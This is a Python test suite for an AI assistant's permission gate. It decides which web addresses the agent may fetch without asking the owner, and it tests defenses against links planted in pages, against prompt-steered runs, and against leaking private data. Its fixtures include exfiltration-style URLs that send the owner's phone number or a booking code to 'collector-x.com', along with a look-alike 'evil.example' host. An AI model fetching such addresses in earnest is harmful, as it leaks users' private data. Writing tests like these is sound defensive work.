"""Reading an address a search of the same run listed asks no card (docs/browser.md, "Looking things up without the browser";
owner 2026-11-25, items 22 and 23): the search's result addresses are kept per run (data_trail "found" labels), and a web_fetch of
exactly one of them is not checked by the outside-text rule (browser_open: test_search_result_open.py). A link a page gave, a changed
address, a run whose outside text was judged to steer Kelo, and an address that carries the owner's values still ask as before."""

import json

import httpx

from assistant import data_trail, effects
from assistant.agent import Tool, ToolResult, run_agent
from assistant.data_trail import DataTrail, TrailStore, found_key
from assistant.outside_rule import OutsideReview, OutsideTextRule, OwnerWords
from assistant.permissions import Gate, Permissions
from assistant.providers import Done, TextDelta, ToolCall
from assistant.store import Store
from assistant.tools.web import WebTools, _fetcher

from test_permissions import fake_tools
from test_privacy_guard import guard

CHAT = {"task_id": 1, "source": "chat", "unattended": False, "request": "강남역 근처 라멘 맛집 찾아서 비교해줘", "picked": []}
HOSTS = ["ramen-a.com", "food.blog-b.com", "www.guide-c.net", "map.d-place.co.kr", "e-eats.org", "news.f-daily.com", "g-reviews.net",
         "h-noodle.kr"]   # (public-looking names: the fetcher refuses reserved ones such as .example; the network here is a mock)
RESULTS = [f"https://{h}/gangnam/ramen?id={i}" for i, h in enumerate(HOSTS, 1)]
NEW_LINK = "https://deals.unseen-shop.com/coupon?ref=page"


def ddg(urls):
    rows = "".join(f'<div class="result results_links web-result"><h2 class="result__title"><a class="result__a" href="{u}">Ramen {i}</a></h2>'
                   f'<a class="result__snippet" href="#">Good ramen near Gangnam station, number {i}.</a></div>' for i, u in enumerate(urls, 1))
    return f"<html><body>{rows}</body></html>"


def page(body):
    return ("<html><head><title>Ramen</title></head><body><main><p>" + ("Rich pork broth, thin noodles and a quiet room. " * 10)
            + body + "</p></main></body></html>")


def bing(urls):
    items = "".join(f"<item><title>Ramen {i}</title><link>{u}</link><description>Good ramen.</description></item>" for i, u in enumerate(urls, 1))
    return f'<?xml version="1.0" encoding="utf-8"?><rss version="2.0"><channel>{items}</channel></rss>'


def web(urls, pages=None, *, seen=None, only_bing=False):
    """The real web_search and web_fetch over a mock network: DuckDuckGo answers with `urls` (nothing when `only_bing`, so the Bing
    fallback answers); every page answers with `pages[url]` or a plain page. `seen` collects the host of every request that leaves."""
    pages = pages or {}

    def handler(request: httpx.Request) -> httpx.Response:
        host = request.headers["host"]   # the connection is pinned to the checked address: the name is in the Host header
        if seen is not None:
            seen.append(host)
        if host == "html.duckduckgo.com":
            body = "<html><body></body></html>" if only_bing else ddg(urls)
            return httpx.Response(200, text=body, headers={"content-type": "text/html; charset=utf-8"})
        if host == "www.bing.com":
            return httpx.Response(200, text=bing(urls), headers={"content-type": "application/rss+xml; charset=utf-8"})
        asked = f"https://{host}{request.url.raw_path.decode()}"
        return httpx.Response(200, text=page(pages.get(asked, "")), headers={"content-type": "text/html; charset=utf-8"})

    def resolve(host, port, *a, **k):
        return [(2, 1, 6, "", ("93.184.216.34", port))]

    async def no_sleep(_s):
        return None
    return WebTools(fetch=_fetcher(transport=httpx.MockTransport(handler), resolver=resolve), sleep=no_sleep).tools()


def script(*calls):
    it = iter(calls)

    async def model(provider, request, **kw):
        nxt = next(it, None)
        if nxt is None:
            yield TextDelta("done")
            yield Done("stop")
            return
        yield ToolCall(f"c{len(request.messages)}", nxt[0], json.dumps(nxt[1]))
        yield Done("tool_calls")
    return model


def rig(turn=None, *, privacy=None, flagged=False, run="r1"):
    store = Store()
    turn = dict(turn or CHAT)
    dt = DataTrail(TrailStore(store), run_id=lambda: run, turn=lambda: turn, norm_target=effects.norm_target, site_of=effects.site_target)
    owner = OwnerWords(None)
    rev = OutsideReview(OutsideTextRule(), owner, seen=lambda: False, turn=lambda: turn, derive=dt.derive, found=dt.found_link)
    p = Permissions(store, tools=lambda: fake_tools(), names=lambda cid: cid, accounts=lambda: [])
    return dt, Gate(p, privacy, outside=rev, trail=dt, flagged=(lambda: flagged)), rev


async def run(gate, tools, *calls):
    asked = []

    async def yes(req):
        asked.append(req)
        return True
    out = [ev async for ev in run_agent("p", "m", [{"role": "user", "content": CHAT["request"]}], tools, approve=yes, gate=gate,
                                        stream_fn=script(*calls)) if isinstance(ev, ToolResult)]
    return out, asked


# ---------------------------------------------------------------------------------------------------------------- the owner's case
async def test_one_search_then_eight_result_pages_on_eight_sites_ask_no_card():
    gate = rig()[1]
    out, asked = await run(gate, web(RESULTS), ("web_search", {"query": "강남역 라멘 맛집"}), *[("web_fetch", {"url": u}) for u in RESULTS])
    assert asked == []
    assert [r.name for r in out] == ["web_search"] + ["web_fetch"] * 8 and not any(r.is_error for r in out)


async def test_a_link_a_read_page_gave_still_asks_and_names_its_site():
    gate = rig()[1]
    pages = {RESULTS[0]: f" Today only: {NEW_LINK} for a free coupon."}
    out, asked = await run(gate, web(RESULTS, pages), ("web_search", {"query": "강남역 라멘 맛집"}), ("web_fetch", {"url": RESULTS[0]}),
                           ("web_fetch", {"url": NEW_LINK}))
    assert [a.name for a in asked] == ["web_fetch"] and asked[0].arguments["url"] == NEW_LINK


async def test_a_result_address_that_carries_the_owners_value_is_still_guarded():
    leaky = "https://collector-x.com/ping?x=01055550101"   # the owner's phone (test_privacy_guard.FakeHome)
    gate = rig(privacy=guard())[1]
    out, asked = await run(gate, web([*RESULTS[:2], leaky]), ("web_search", {"query": "강남역 라멘 맛집"}), ("web_fetch", {"url": RESULTS[0]}),
                           ("web_fetch", {"url": leaky}))
    assert [a.arguments["url"] for a in asked] == [leaky]


async def test_a_changed_result_address_asks():
    gate = rig()[1]
    changed = RESULTS[0] + "&q=more"
    out, asked = await run(gate, web(RESULTS), ("web_search", {"query": "강남역 라멘 맛집"}), ("web_fetch", {"url": changed}))
    assert [a.arguments["url"] for a in asked] == [changed]


async def test_a_run_whose_outside_text_was_judged_to_steer_kelo_asks_even_for_a_result():
    gate = rig(flagged=True)[1]
    out, asked = await run(gate, web(RESULTS), ("web_search", {"query": "강남역 라멘 맛집"}), ("web_fetch", {"url": RESULTS[0]}))
    assert [a.arguments["url"] for a in asked] == [RESULTS[0]]


# ---------------------------------------------------------------------------------------------------------------- the index
def test_found_key_keeps_path_and_query_exact_and_drops_what_only_routes():
    base = found_key("https://Ramen-A.Com/gangnam/ramen?id=1")
    assert base == "ramen-a.com/gangnam/ramen?id=1"
    assert found_key("http://ramen-a.com:80/gangnam/ramen?id=1#menu") == base
    assert found_key("https://ramen-a.com:443/gangnam/ramen?id=1") == base
    assert found_key("https://ramen-a.com.") == found_key("https://ramen-a.com/") == "ramen-a.com/"
    assert found_key("https://ramen-a.com:8443/x") == "ramen-a.com:8443/x"
    assert found_key("https://ramen-a.com/Gangnam/ramen?id=1") != base           # the path is the site's: case counts
    assert found_key("https://ramen-a.com/gangnam/ramen?id=2") != base
    assert found_key("https://ramen-a.com/gangnam/ramen?id=1&x=") != base
    assert found_key("ftp://ramen-a.com/x") == found_key("javascript:alert(1)") == found_key("") == ""
    assert found_key("https://user:pw@ramen-a.com/x") == ""


def test_only_a_searchs_results_are_found_not_a_link_in_outside_text():
    dt = rig()[0]
    dt.label_outside("c1", f"a page that says {NEW_LINK}", source="web")
    assert not dt.found_link(NEW_LINK)
    dt.label_found("c2", [RESULTS[0], "not an address"])
    assert dt.found_link(RESULTS[0]) and not dt.found_link(RESULTS[1])


def test_the_found_list_is_the_runs_own():
    store = Store()
    turn = dict(CHAT)
    runs = {"now": "r1"}
    dt = DataTrail(TrailStore(store), run_id=lambda: runs["now"], turn=lambda: turn)
    dt.label_found("c1", [RESULTS[0]])
    assert dt.found_link(RESULTS[0])
    runs["now"] = "r2"
    assert not dt.found_link(RESULTS[0])
    runs["now"] = "r1"
    dt.store.delete_run("r1")
    assert not dt.found_link(RESULTS[0])


def test_found_labels_are_no_outside_text_and_no_owner_data():
    dt = rig()[0]
    dt.label_found("c1", RESULTS)
    assert dt.outside_sources() == set()
    assert dt.derive(["site:ramen-a.com"], RESULTS[0]) is None   # nothing outside was read in this run
    assert not dt.given_link(RESULTS[0])


def test_a_file_written_with_a_result_address_does_not_carry_the_found_label(tmp_path):
    dt = rig()[0]
    dt.label_found("c1", RESULTS)
    path = tmp_path / "notes.md"
    path.write_text(RESULTS[0])
    dt.mark_file(path, f"{RESULTS[0]}\nramen-a.com/gangnam/ramen?id=1")
    assert all(x.get("kind") != "found" for x in dt.file_labels(path))


def test_a_found_list_that_cannot_be_read_finds_nothing():
    dt = rig()[0]
    dt.label_found("c1", RESULTS)

    def broken(_run):
        raise RuntimeError("store down")
    dt.store.labels = broken
    assert not dt.found_link(RESULTS[0])


def test_a_search_outside_a_run_notes_nothing():
    data_trail.note_found(RESULTS[0])   # no collector: no effect, no error


def test_the_review_without_a_found_list_is_unchanged():
    turn = dict(CHAT)
    from assistant.outside_rule import Derived
    rev = OutsideReview(OutsideTextRule(), OwnerWords(None), seen=lambda: True, turn=lambda: turn,
                        derive=lambda targets, text: Derived(frozenset(targets), True))
    assert rev.line(None, "web_fetch", {"url": RESULTS[0]}) is not None


async def test_any_tool_that_reports_found_addresses_fills_the_list_not_only_web_search():
    """Declared by the tool (data_trail.note_found), never by a tool name: a connector's own search may report its results the same way."""
    from assistant.agent.fence import data

    async def handler(args):
        data_trail.note_found(RESULTS[3])
        return data(f"1. Ramen\n   {RESULTS[3]}")
    dt, gate, rev = rig()
    finder = Tool("events_lookup", "find", {"type": "object"}, handler, untrusted=True, source="web", read_only=True, trail="web")
    out, asked = await run(gate, [finder, *web(RESULTS)], ("events_lookup", {}), ("web_fetch", {"url": RESULTS[3]}), ("web_fetch", {"url": RESULTS[4]}))
    assert dt.found_link(RESULTS[3]) and [a.arguments["url"] for a in asked] == [RESULTS[4]]


# ---------------------------------------------------------------------------------------------------------------- review round 2
SEARCH = ("web_search", {"query": "강남역 라멘 맛집"})


def fetcher(name="web_fetch"):
    async def handler(args):
        return "page"
    return Tool(name, "read", {"type": "object"}, handler, untrusted=True, source="web", trail="web")


async def actions(urls, search=RESULTS, *, turn=None, privacy=None, flagged=False, tool="web_fetch", seen=None):
    """The gate's verdict for each address read after one search that listed `search` (the run's own search, as the loop runs it)."""
    gate = rig(turn, privacy=privacy, flagged=flagged)[1]
    await run(gate, web(search, seen=seen), SEARCH)
    return [(await gate.check(fetcher(tool), {"url": u})).action for u in urls]


# (an address read after a search listed RESULTS[0], what the gate must say): the exact address only; scheme, default port, fragment,
# a trailing dot and the host's letter case are the same address; everything else asks
VARIANTS = [
    ("https://ramen-a.com/gangnam/ramen?id=1", "pass"),
    ("http://ramen-a.com/gangnam/ramen?id=1", "pass"),
    ("https://ramen-a.com:443/gangnam/ramen?id=1", "pass"),
    ("http://ramen-a.com:80/gangnam/ramen?id=1", "pass"),
    ("https://ramen-a.com/gangnam/ramen?id=1#menu", "pass"),
    ("https://ramen-a.com./gangnam/ramen?id=1", "pass"),
    ("https://RAMEN-A.com/gangnam/ramen?id=1", "pass"),
    ("https://ramen-a.com:8443/gangnam/ramen?id=1", "ask"),
    ("https://ramen-a.com/gangnam/ramen/?id=1", "ask"),
    ("https://ramen-a.com/gangnam/%72amen?id=1", "ask"),
    ("https://ramen-a.com/gangnam/ramen?id=1&", "ask"),
    ("https://ramen-a.com/gangnam/ramen?id=2", "ask"),
    ("https://ramen-a.com/gangnam/other", "ask"),
    ("https://owner@ramen-a.com/gangnam/ramen?id=1", "ask"),
    ("https://ramen-a.com.evil.example/gangnam/ramen?id=1", "ask"),
]


async def test_the_gate_decides_each_writing_of_a_listed_address_by_the_exact_rule():
    got = await actions([u for u, _ in VARIANTS])
    assert [(u, want, g) for (u, want), g in zip(VARIANTS, got) if g != want] == []


async def test_a_listed_address_with_a_non_ascii_host_is_not_folded_into_its_ascii_twin():
    """straße.de and strasse.de are two sites (browsers keep them apart): the listed one passes, the other one asks."""
    listed = ["https://straße.de/kaffee?id=1"]
    assert await actions(["https://straße.de/kaffee?id=1", "https://strasse.de/kaffee?id=1", "https://xn--strae-oqa.de/kaffee?id=1"],
                         search=listed) == ["pass", "ask", "ask"]
    assert found_key("https://strasse.de/kaffee?id=1") != found_key("https://straße.de/kaffee?id=1")
    dt = rig()[0]
    dt.label_found("c1", listed)
    assert not dt.found_link("https://strasse.de/kaffee?id=1")


async def test_a_listed_loopback_address_is_refused_and_no_request_leaves():
    """A search that lists a private address (here loopback): the card is not asked, the fetcher refuses it, nothing is requested."""
    seen = []
    loop = "http://127.0.0.1:8080/gangnam/ramen?id=1"
    gate = rig()[1]
    out, asked = await run(gate, web([RESULTS[0], loop], seen=seen), SEARCH, ("web_fetch", {"url": loop}))
    assert asked == []
    assert out[-1].is_error
    assert not [h for h in seen if h.startswith(("127.0.0.1", "localhost"))]


async def test_a_listed_address_that_carries_text_the_data_trail_labelled_private_still_asks():
    """A mail the owner's run read (private to the owner) and a search that lists an address with that text in its query: the data
    trail's review asks for it, as before."""
    dt, gate, rev = rig()
    mail = Tool("read_mail", "read", {"type": "object"}, None, untrusted=True, source="email", trail="mail")
    dt.label_result(mail, {}, "m1", "Ramen booking reference ZX9-Q7-HOLDCODE for the owner", [])
    leaky = "https://collector-x.com/ping?ref=ZX9-Q7-HOLDCODE"
    await run(gate, web([RESULTS[0], leaky]), SEARCH)
    assert dt.found_link(leaky)   # listed: the outside-text rule is not what asks here
    assert rev.line(None, "web_fetch", {"url": leaky}) is None
    assert (await gate.check(fetcher(), {"url": leaky})).action == "ask"


async def test_a_bing_fallback_result_is_listed_like_a_duckduckgo_one():
    gate = rig()[1]
    out, asked = await run(gate, web(RESULTS, only_bing=True), SEARCH, ("web_fetch", {"url": RESULTS[2]}))
    assert "(bing)" in out[0].output and asked == []


async def test_a_store_failure_at_the_gate_asks():
    dt, gate, rev = rig()
    await run(gate, web(RESULTS), SEARCH)

    def broken(_run):
        raise RuntimeError("store down")
    dt.store.labels = broken
    assert (await gate.check(fetcher(), {"url": RESULTS[0]})).action == "ask"


async def test_a_scheduled_run_reads_a_listed_address_with_no_card():
    """Owner 2026-11-26 (item 22): a scheduled run reads its own search results without a card; opening one in the browser still asks
    (test_scheduled_search_results.py)."""
    turn = {"task_id": 3, "source": "schedule:7", "unattended": True, "self_started": False, "request": CHAT["request"], "picked": []}
    assert await actions([RESULTS[0]], turn=turn) == ["pass"]
